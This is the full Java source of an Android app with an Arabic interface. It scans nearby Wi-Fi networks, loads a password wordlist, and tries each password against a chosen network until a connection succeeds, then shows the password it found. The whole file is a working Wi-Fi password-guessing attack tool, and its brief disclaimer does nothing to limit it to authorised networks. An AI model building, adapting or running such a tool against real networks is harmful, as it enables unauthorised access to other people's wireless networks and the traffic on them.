package com.tyz.wifichk;

import android.Manifest;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.net.NetworkRequest;
import android.net.Uri;
import android.net.wifi.ScanResult;
import android.net.wifi.WifiConfiguration;
import android.net.wifi.WifiManager;
import android.net.wifi.WifiNetworkSpecifier;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.OpenableColumns;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.view.animation.AlphaAnimation;
import android.view.animation.Animation;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.ScrollView;
import android.widget.TextView;

import java.io.BufferedReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.util.ArrayList;
import java.util.Collections;
import java.util.List;

public class MainActivity extends android.app.Activity {

    private static final int PERM_REQ = 100;
    private static final int FILE_PICK = 200;
    private static final int BG_DARK = 0xFF0D0D0D;
    private static final int BG_CARD = 0xFF1A1A1A;
    private static final int ACCENT = 0xFF00D4AA;
    private static final int TEXT_PRIMARY = 0xFFEEEEEE;
    private static final int TEXT_DIM = 0xFF777777;
    private static final int RED = 0xFFFF4757;
    private static final int YELLOW = 0xFFFFD93D;

    private WifiManager wifiManager;
    private ConnectivityManager connManager;
    private Handler handler = new Handler(Looper.getMainLooper());

    private String selectedSSID = null;
    private String selectedBSSID = null;
    private String selectedEncryption = "";
    private int selectedStrength = 0;
    private int selectedChannel = 0;

    private List<String> wordlist = new ArrayList<>();
    private String wordlistFileName = "";

    private LinearLayout networkListLayout;
    private LinearLayout detailPanel;
    private TextView ssidText, encText, strengthText, channelText;
    private TextView checkTimeText;
    private ProgressBar seekBar;
    private TextView wordlistCountText, wordlistNameText;
    private TextView currentPassText, progressCountText;
    private View startButton, stopButton, loadFileButton, backButton;
    private ScrollView passwordListScroll;
    private LinearLayout passwordListLayout;
    private LinearLayout progressPanel;
    private TextView resultText;

    private ConnectivityManager.NetworkCallback activeCallback = null;
    private volatile boolean running = false;
    private volatile boolean stopRequested = false;
    private long startTime = 0;
    private int currentIndex = 0;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        wifiManager = (WifiManager) getApplicationContext().getSystemService(WIFI_SERVICE);
        connManager = (ConnectivityManager) getSystemService(CONNECTIVITY_SERVICE);
        buildUI();
        requestPerms();
    }

    private void requestPerms() {
        List<String> perms = new ArrayList<>();
        perms.add(Manifest.permission.ACCESS_FINE_LOCATION);
        perms.add(Manifest.permission.ACCESS_COARSE_LOCATION);
        if (Build.VERSION.SDK_INT >= 33) perms.add(Manifest.permission.NEARBY_WIFI_DEVICES);
        boolean need = false;
        for (String p : perms) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) { need = true; break; }
        }
        if (need) requestPermissions(perms.toArray(new String[0]), PERM_REQ);
        else startScan();
    }

    @Override
    public void onRequestPermissionsResult(int req, String[] perms, int[] results) {
        if (req == PERM_REQ) {
            boolean ok = true;
            for (int r : results) if (r != PackageManager.PERMISSION_GRANTED) { ok = false; break; }
            if (ok) startScan();
        }
    }

    // ─── UI ────────────────────────────────────────────────────

    private void buildUI() {
        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(BG_DARK);
        scroll.setFillViewport(true);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        int pad = dp(16);
        root.setPadding(pad, dp(40), pad, pad);

        // ── NETWORK LIST SCREEN ──
        TextView scanTitle = new TextView(this);
        scanTitle.setText("اختر شبكة");
        scanTitle.setTextSize(TypedValue.COMPLEX_UNIT_SP, 22);
        scanTitle.setTextColor(TEXT_PRIMARY);
        scanTitle.setTypeface(Typeface.DEFAULT_BOLD);
        scanTitle.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams stLp = matchWrap();
        stLp.bottomMargin = dp(14);
        root.addView(scanTitle, stLp);

        networkListLayout = new LinearLayout(this);
        networkListLayout.setOrientation(LinearLayout.VERTICAL);
        root.addView(networkListLayout, matchWrap());

        // ── DETAIL SCREEN ──
        detailPanel = new LinearLayout(this);
        detailPanel.setOrientation(LinearLayout.VERTICAL);
        detailPanel.setVisibility(View.GONE);

        // back + title
        LinearLayout topRow = new LinearLayout(this);
        topRow.setOrientation(LinearLayout.HORIZONTAL);
        topRow.setGravity(Gravity.CENTER_VERTICAL);

        backButton = makeTextBtn("←", TEXT_PRIMARY, 22, v -> {
            if (!running) {
                detailPanel.setVisibility(View.GONE);
                networkListLayout.setVisibility(View.VISIBLE);
                // reset
                wordlist.clear();
                passwordListScroll.setVisibility(View.GONE);
                wordlistNameText.setVisibility(View.GONE);
                wordlistCountText.setVisibility(View.GONE);
                startButton.setVisibility(View.GONE);
                resultText.setVisibility(View.GONE);
            }
        });
        backButton.setPadding(0, 0, dp(12), 0);
        topRow.addView(backButton);

        ssidText = new TextView(this);
        ssidText.setTextSize(TypedValue.COMPLEX_UNIT_SP, 22);
        ssidText.setTextColor(TEXT_PRIMARY);
        ssidText.setTypeface(Typeface.DEFAULT_BOLD);
        topRow.addView(ssidText, lp(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        detailPanel.addView(topRow, matchWrap());

        // info lines
        encText = addInfoLine(detailPanel, "🔐", "ENCRYPTION", dp(18));
        strengthText = addInfoLine(detailPanel, "📶", "STRENGTH", dp(10));
        channelText = addInfoLine(detailPanel, "🔧", "CHANNEL", dp(10));
        checkTimeText = addInfoLine(detailPanel, "🛡", "Check time", dp(10));

        // seek-style progress bar
        seekBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        seekBar.setMax(100);
        seekBar.setProgress(0);
        LinearLayout.LayoutParams sbLp = matchWrap();
        sbLp.topMargin = dp(14);
        detailPanel.addView(seekBar, sbLp);

        // disclaimer
        TextView disc = new TextView(this);
        disc.setText("تذكير // انا غير مسؤال عن استخدامك الخطاء\nاستخدمه على شبكات مسرحة لك اختراقها");
        disc.setTextSize(TypedValue.COMPLEX_UNIT_SP, 13);
        disc.setTextColor(TEXT_DIM);
        disc.setGravity(Gravity.RIGHT);
        disc.setPadding(dp(10), dp(10), dp(10), dp(10));
        disc.setBackground(makeRoundRect(BG_CARD, dp(8)));
        LinearLayout.LayoutParams dLp = matchWrap();
        dLp.topMargin = dp(14);
        detailPanel.addView(disc, dLp);

        // load file button
        loadFileButton = makeBtn("📂  تحميل ملف كلمات المرور", ACCENT, v -> pickFile());
        LinearLayout.LayoutParams lfLp = matchWrap();
        lfLp.topMargin = dp(14);
        detailPanel.addView(loadFileButton, lfLp);

        // file name
        wordlistNameText = new TextView(this);
        wordlistNameText.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12);
        wordlistNameText.setTextColor(TEXT_DIM);
        wordlistNameText.setGravity(Gravity.CENTER);
        wordlistNameText.setVisibility(View.GONE);
        LinearLayout.LayoutParams wnLp = matchWrap();
        wnLp.topMargin = dp(4);
        detailPanel.addView(wordlistNameText, wnLp);

        // password list
        passwordListScroll = new ScrollView(this);
        passwordListScroll.setBackground(makeRoundRect(0xFF111111, dp(8)));
        passwordListScroll.setVisibility(View.GONE);
        LinearLayout.LayoutParams plLp = matchWrap();
        plLp.topMargin = dp(10);
        plLp.height = dp(260);

        passwordListLayout = new LinearLayout(this);
        passwordListLayout.setOrientation(LinearLayout.VERTICAL);
        passwordListLayout.setPadding(dp(12), dp(8), dp(12), dp(8));
        passwordListScroll.addView(passwordListLayout);
        detailPanel.addView(passwordListScroll, plLp);

        // count
        wordlistCountText = new TextView(this);
        wordlistCountText.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12);
        wordlistCountText.setTextColor(ACCENT);
        wordlistCountText.setGravity(Gravity.CENTER);
        wordlistCountText.setVisibility(View.GONE);
        LinearLayout.LayoutParams wcLp = matchWrap();
        wcLp.topMargin = dp(6);
        detailPanel.addView(wordlistCountText, wcLp);

        // start button
        startButton = makeBtn("▶  ابدأ الفحص", ACCENT, v -> startCheck());
        startButton.setVisibility(View.GONE);
        LinearLayout.LayoutParams sLp = matchWrap();
        sLp.topMargin = dp(12);
        detailPanel.addView(startButton, sLp);

        // progress panel
        progressPanel = new LinearLayout(this);
        progressPanel.setOrientation(LinearLayout.VERTICAL);
        progressPanel.setVisibility(View.GONE);

        currentPassText = new TextView(this);
        currentPassText.setTextSize(TypedValue.COMPLEX_UNIT_SP, 15);
        currentPassText.setTextColor(YELLOW);
        currentPassText.setGravity(Gravity.CENTER);
        currentPassText.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        LinearLayout.LayoutParams cpLp = matchWrap();
        cpLp.topMargin = dp(10);
        progressPanel.addView(currentPassText, cpLp);

        progressCountText = new TextView(this);
        progressCountText.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12);
        progressCountText.setTextColor(TEXT_DIM);
        progressCountText.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams pcLp = matchWrap();
        pcLp.topMargin = dp(4);
        progressPanel.addView(progressCountText, pcLp);

        detailPanel.addView(progressPanel, matchWrap());

        // stop
        stopButton = makeBtn("⏹  إيقاف", RED, v -> stopRequested = true);
        stopButton.setVisibility(View.GONE);
        LinearLayout.LayoutParams stpLp = matchWrap();
        stpLp.topMargin = dp(10);
        detailPanel.addView(stopButton, stpLp);

        // result
        resultText = new TextView(this);
        resultText.setTextSize(TypedValue.COMPLEX_UNIT_SP, 16);
        resultText.setGravity(Gravity.CENTER);
        resultText.setTypeface(Typeface.DEFAULT_BOLD);
        resultText.setVisibility(View.GONE);
        LinearLayout.LayoutParams rLp = matchWrap();
        rLp.topMargin = dp(14);
        detailPanel.addView(resultText, rLp);

        // credit
        TextView credit = new TextView(this);
        credit.setText("@4.tyz");
        credit.setTextSize(TypedValue.COMPLEX_UNIT_SP, 11);
        credit.setTextColor(0xFF333333);
        credit.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams crLp = matchWrap();
        crLp.topMargin = dp(24);
        detailPanel.addView(credit, crLp);

        root.addView(detailPanel, matchWrap());

        scroll.addView(root, new ScrollView.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));
        setContentView(scroll);
    }

    private TextView addInfoLine(LinearLayout parent, String icon, String label, int topMargin) {
        TextView tv = new TextView(this);
        tv.setTextSize(TypedValue.COMPLEX_UNIT_SP, 15);
        tv.setTextColor(TEXT_PRIMARY);
        tv.setTypeface(Typeface.DEFAULT_BOLD);
        tv.setText(icon + "  " + label + " :  —");
        LinearLayout.LayoutParams lp = matchWrap();
        lp.topMargin = topMargin;
        parent.addView(tv, lp);
        return tv;
    }

    private View makeBtn(String text, int color, View.OnClickListener listener) {
        TextView btn = new TextView(this);
        btn.setText(text);
        btn.setTextSize(TypedValue.COMPLEX_UNIT_SP, 15);
        btn.setTextColor(0xFF0D0D0D);
        btn.setTypeface(Typeface.DEFAULT_BOLD);
        btn.setGravity(Gravity.CENTER);
        btn.setPadding(dp(16), dp(13), dp(16), dp(13));
        btn.setBackground(makeRoundRect(color, dp(10)));
        btn.setClickable(true);
        btn.setOnClickListener(listener);
        return btn;
    }

    private View makeTextBtn(String text, int color, int size, View.OnClickListener listener) {
        TextView tv = new TextView(this);
        tv.setText(text);
        tv.setTextSize(TypedValue.COMPLEX_UNIT_SP, size);
        tv.setTextColor(color);
        tv.setClickable(true);
        tv.setOnClickListener(listener);
        return tv;
    }

    // ─── SCAN ──────────────────────────────────────────────────

    private void startScan() {
        if (!wifiManager.isWifiEnabled()) return;
        registerReceiver(new BroadcastReceiver() {
            @Override
            public void onReceive(Context context, Intent intent) {
                try { unregisterReceiver(this); } catch (Exception ignored) {}
                displayNetworks();
            }
        }, new IntentFilter(WifiManager.SCAN_RESULTS_AVAILABLE_ACTION));
        if (!wifiManager.startScan()) handler.postDelayed(this::displayNetworks, 500);
    }

    private void displayNetworks() {
        List<ScanResult> results;
        try { results = wifiManager.getScanResults(); } catch (SecurityException e) { return; }

        java.util.Map<String, ScanResult> best = new java.util.LinkedHashMap<>();
        for (ScanResult r : results) {
            if (r.SSID == null || r.SSID.isEmpty()) continue;
            ScanResult ex = best.get(r.SSID);
            if (ex == null || r.level > ex.level) best.put(r.SSID, r);
        }
        List<ScanResult> filtered = new ArrayList<>(best.values());
        Collections.sort(filtered, (a, b) -> b.level - a.level);

        networkListLayout.removeAllViews();
        for (ScanResult r : filtered) addNetworkItem(r);
    }

    private void addNetworkItem(ScanResult result) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setPadding(dp(14), dp(14), dp(14), dp(14));
        row.setBackground(makeRoundRect(BG_CARD, dp(8)));
        row.setClickable(true);

        int bars = WifiManager.calculateSignalLevel(result.level, 5);
        TextView sig = new TextView(this);
        String b = "";
        for (int i = 0; i < 4; i++) b += (i < bars) ? "▰" : "▱";
        sig.setText(b);
        sig.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14);
        sig.setTextColor(bars >= 3 ? ACCENT : bars >= 2 ? YELLOW : RED);
        LinearLayout.LayoutParams sLp = lp(ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        sLp.rightMargin = dp(10);
        row.addView(sig, sLp);

        LinearLayout info = new LinearLayout(this);
        info.setOrientation(LinearLayout.VERTICAL);

        TextView name = new TextView(this);
        name.setText(result.SSID);
        name.setTextSize(TypedValue.COMPLEX_UNIT_SP, 15);
        name.setTextColor(TEXT_PRIMARY);
        name.setTypeface(Typeface.DEFAULT_BOLD);
        info.addView(name);

        TextView det = new TextView(this);
        det.setText(getSecurity(result) + "  •  " + result.level + " dBm  •  CH " + getChannel(result));
        det.setTextSize(TypedValue.COMPLEX_UNIT_SP, 11);
        det.setTextColor(TEXT_DIM);
        info.addView(det);

        row.addView(info, lp(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        TextView arrow = new TextView(this);
        arrow.setText("›");
        arrow.setTextSize(TypedValue.COMPLEX_UNIT_SP, 20);
        arrow.setTextColor(TEXT_DIM);
        row.addView(arrow);

        row.setOnClickListener(v -> selectNetwork(result));

        LinearLayout.LayoutParams rLp = matchWrap();
        rLp.bottomMargin = dp(6);
        networkListLayout.addView(row, rLp);
    }

    private void selectNetwork(ScanResult r) {
        selectedSSID = r.SSID;
        selectedBSSID = r.BSSID;
        selectedEncryption = getSecurity(r);
        selectedStrength = r.level;
        selectedChannel = getChannel(r);

        ssidText.setText(r.SSID);
        encText.setText("🔐  ENCRYPTION :  " + selectedEncryption);
        strengthText.setText("📶  STRENGTH :  " + selectedStrength);
        channelText.setText("🔧  CHANNEL :  " + selectedChannel);
        checkTimeText.setText("🛡  Check time:  0.0");
        seekBar.setProgress(0);
        resultText.setVisibility(View.GONE);
        progressPanel.setVisibility(View.GONE);
        stopButton.setVisibility(View.GONE);

        networkListLayout.setVisibility(View.GONE);
        detailPanel.setVisibility(View.VISIBLE);
    }

    // ─── FILE PICKER ───────────────────────────────────────────

    private void pickFile() {
        if (running) return;
        Intent intent = new Intent(Intent.ACTION_OPEN_DOCUMENT);
        intent.addCategory(Intent.CATEGORY_OPENABLE);
        intent.setType("text/*");
        try {
            startActivityForResult(intent, FILE_PICK);
        } catch (Exception e) {
            Intent fb = new Intent(Intent.ACTION_GET_CONTENT);
            fb.setType("*/*");
            startActivityForResult(fb, FILE_PICK);
        }
    }

    @Override
    protected void onActivityResult(int req, int res, Intent data) {
        if (req == FILE_PICK && res == RESULT_OK && data != null && data.getData() != null) {
            loadWordlist(data.getData());
        }
    }

    private void loadWordlist(Uri uri) {
        wordlist.clear();
        try {
            String name = "wordlist.txt";
            try (Cursor c = getContentResolver().query(uri, null, null, null, null)) {
                if (c != null && c.moveToFirst()) {
                    int idx = c.getColumnIndex(OpenableColumns.DISPLAY_NAME);
                    if (idx >= 0) name = c.getString(idx);
                }
            }
            wordlistFileName = name;

            InputStream is = getContentResolver().openInputStream(uri);
            BufferedReader reader = new BufferedReader(new InputStreamReader(is));
            String line;
            while ((line = reader.readLine()) != null) {
                line = line.trim();
                if (!line.isEmpty()) wordlist.add(line);
            }
            reader.close();
        } catch (Exception e) {
            wordlist.clear();
            return;
        }

        if (wordlist.isEmpty()) return;

        wordlistNameText.setText("📄 " + wordlistFileName);
        wordlistNameText.setVisibility(View.VISIBLE);
        wordlistCountText.setText(wordlist.size() + " كلمة مرور");
        wordlistCountText.setVisibility(View.VISIBLE);

        // show numbered list like original APK
        passwordListLayout.removeAllViews();
        for (int i = 0; i < wordlist.size(); i++) {
            TextView tv = new TextView(this);
            tv.setText((i + 1) + "    " + wordlist.get(i));
            tv.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14);
            tv.setTextColor(TEXT_PRIMARY);
            tv.setTypeface(Typeface.MONOSPACE);
            tv.setPadding(0, dp(3), 0, dp(3));
            passwordListLayout.addView(tv, matchWrap());
        }
        passwordListScroll.setVisibility(View.VISIBLE);
        startButton.setVisibility(View.VISIBLE);
    }

    // ─── CHECK ENGINE ──────────────────────────────────────────

    private void startCheck() {
        if (running || wordlist.isEmpty() || selectedSSID == null) return;

        running = true;
        stopRequested = false;
        currentIndex = 0;
        startTime = System.currentTimeMillis();

        startButton.setVisibility(View.GONE);
        loadFileButton.setEnabled(false);
        loadFileButton.setAlpha(0.4f);
        backButton.setEnabled(false);
        backButton.setAlpha(0.3f);
        stopButton.setVisibility(View.VISIBLE);
        progressPanel.setVisibility(View.VISIBLE);
        resultText.setVisibility(View.GONE);
        seekBar.setMax(wordlist.size());
        seekBar.setProgress(0);

        runNext();
    }

    private void runNext() {
        if (stopRequested || currentIndex >= wordlist.size()) {
            handler.post(() -> finishCheck(false, null));
            return;
        }

        String pass = wordlist.get(currentIndex);
        handler.post(() -> {
            currentPassText.setText("جاري: " + pass);
            progressCountText.setText((currentIndex + 1) + " / " + wordlist.size());
            seekBar.setProgress(currentIndex + 1);
            float elapsed = (System.currentTimeMillis() - startTime) / 1000f;
            checkTimeText.setText("🛡  Check time:  " + String.format("%.1f", elapsed));
            highlightCurrent(currentIndex);
        });

        tryPassword(selectedSSID, pass, success -> {
            if (success) {
                handler.post(() -> finishCheck(true, pass));
            } else {
                currentIndex++;
                runNext();
            }
        });
    }

    private void highlightCurrent(int index) {
        for (int i = 0; i < passwordListLayout.getChildCount(); i++) {
            TextView tv = (TextView) passwordListLayout.getChildAt(i);
            if (i == index) {
                tv.setTextColor(YELLOW);
                tv.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
            } else if (i < index) {
                tv.setTextColor(RED);
                tv.setTypeface(Typeface.MONOSPACE);
            } else {
                tv.setTextColor(TEXT_PRIMARY);
                tv.setTypeface(Typeface.MONOSPACE);
            }
        }
        final int idx = index;
        passwordListScroll.post(() -> {
            if (idx < passwordListLayout.getChildCount()) {
                View child = passwordListLayout.getChildAt(idx);
                passwordListScroll.smoothScrollTo(0, child.getTop());
            }
        });
    }

    private void finishCheck(boolean found, String password) {
        running = false;
        stopButton.setVisibility(View.GONE);
        startButton.setVisibility(View.VISIBLE);
        loadFileButton.setEnabled(true);
        loadFileButton.setAlpha(1f);
        backButton.setEnabled(true);
        backButton.setAlpha(1f);

        float elapsed = (System.currentTimeMillis() - startTime) / 1000f;
        checkTimeText.setText("🛡  Check time:  " + String.format("%.1f", elapsed));
        seekBar.setProgress(found ? currentIndex + 1 : wordlist.size());

        resultText.setVisibility(View.VISIBLE);
        if (found) {
            resultText.setText("✔ وجدها!\n🔑 " + password);
            resultText.setTextColor(ACCENT);
            pulseView(resultText);
        } else if (stopRequested) {
            resultText.setText("⏹ تم الإيقاف عند " + currentIndex + " / " + wordlist.size());
            resultText.setTextColor(YELLOW);
        } else {
            resultText.setText("✖ انتهى — ما لقى كلمة مرور صحيحة");
            resultText.setTextColor(RED);
        }
    }

    // ─── WIFI TEST ─────────────────────────────────────────────

    private interface PassCB { void onResult(boolean ok); }

    private void tryPassword(String ssid, String pass, PassCB cb) {
        if (Build.VERSION.SDK_INT >= 29) tryModern(ssid, pass, cb);
        else tryLegacy(ssid, pass, cb);
    }

    private void tryModern(String ssid, String pass, PassCB cb) {
        if (Build.VERSION.SDK_INT < 29) return;
        if (activeCallback != null) {
            try { connManager.unregisterNetworkCallback(activeCallback); } catch (Exception ignored) {}
            activeCallback = null;
        }

        WifiNetworkSpecifier spec = new WifiNetworkSpecifier.Builder()
                .setSsid(ssid).setWpa2Passphrase(pass).build();
        NetworkRequest req = new NetworkRequest.Builder()
                .addTransportType(NetworkCapabilities.TRANSPORT_WIFI)
                .setNetworkSpecifier(spec).build();

        final boolean[] done = {false};
        activeCallback = new ConnectivityManager.NetworkCallback() {
            @Override public void onAvailable(Network n) {
                if (done[0]) return; done[0] = true;
                try { connManager.unregisterNetworkCallback(this); } catch (Exception ignored) {}
                activeCallback = null; cb.onResult(true);
            }
            @Override public void onUnavailable() {
                if (done[0]) return; done[0] = true;
                try { connManager.unregisterNetworkCallback(this); } catch (Exception ignored) {}
                activeCallback = null; cb.onResult(false);
            }
        };

        try { connManager.requestNetwork(req, activeCallback); }
        catch (Exception e) { cb.onResult(false); return; }

        handler.postDelayed(() -> {
            if (!done[0]) {
                done[0] = true;
                try { connManager.unregisterNetworkCallback(activeCallback); } catch (Exception ignored) {}
                activeCallback = null; cb.onResult(false);
            }
        }, 10000);
    }

    @SuppressWarnings("deprecation")
    private void tryLegacy(String ssid, String pass, PassCB cb) {
        WifiConfiguration cfg = new WifiConfiguration();
        cfg.SSID = "\"" + ssid + "\"";
        cfg.preSharedKey = "\"" + pass + "\"";
        cfg.allowedKeyManagement.set(WifiConfiguration.KeyMgmt.WPA_PSK);

        int id = wifiManager.addNetwork(cfg);
        if (id == -1) { cb.onResult(false); return; }
        wifiManager.disconnect();
        if (!wifiManager.enableNetwork(id, true)) { wifiManager.removeNetwork(id); cb.onResult(false); return; }

        handler.postDelayed(() -> {
            android.net.wifi.WifiInfo info = wifiManager.getConnectionInfo();
            boolean ok = info != null && info.getSSID() != null
                    && info.getSSID().replace("\"", "").equals(ssid) && info.getNetworkId() != -1;
            wifiManager.removeNetwork(id);
            wifiManager.reconnect();
            cb.onResult(ok);
        }, 4000);
    }

    // ─── HELPERS ───────────────────────────────────────────────

    private String getSecurity(ScanResult r) {
        String c = r.capabilities;
        if (c.contains("WPA3")) return "WPA3";
        if (c.contains("WPA2")) return "WPA2";
        if (c.contains("WPA")) return "WPA";
        if (c.contains("WEP")) return "WEP";
        return "OPEN";
    }

    private int getChannel(ScanResult r) {
        int f = r.frequency;
        if (f >= 2412 && f <= 2484) return (f - 2412) / 5 + 1;
        if (f >= 5170 && f <= 5825) return (f - 5170) / 5 + 34;
        return 0;
    }

    private void pulseView(View v) {
        AlphaAnimation a = new AlphaAnimation(0.2f, 1f);
        a.setDuration(400); a.setRepeatCount(1); a.setRepeatMode(Animation.REVERSE);
        v.startAnimation(a);
    }

    private GradientDrawable makeRoundRect(int color, int radius) {
        GradientDrawable d = new GradientDrawable();
        d.setShape(GradientDrawable.RECTANGLE); d.setColor(color); d.setCornerRadius(radius);
        return d;
    }

    private int dp(int v) {
        return (int) TypedValue.applyDimension(TypedValue.COMPLEX_UNIT_DIP, v, getResources().getDisplayMetrics());
    }

    private LinearLayout.LayoutParams matchWrap() {
        return new LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
    }

    private LinearLayout.LayoutParams lp(int w, int h) { return new LinearLayout.LayoutParams(w, h); }
    private LinearLayout.LayoutParams lp(int w, int h, float wt) { return new LinearLayout.LayoutParams(w, h, wt); }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        stopRequested = true;
        if (activeCallback != null) {
            try { connManager.unregisterNetworkCallback(activeCallback); } catch (Exception ignored) {}
        }
    }
}
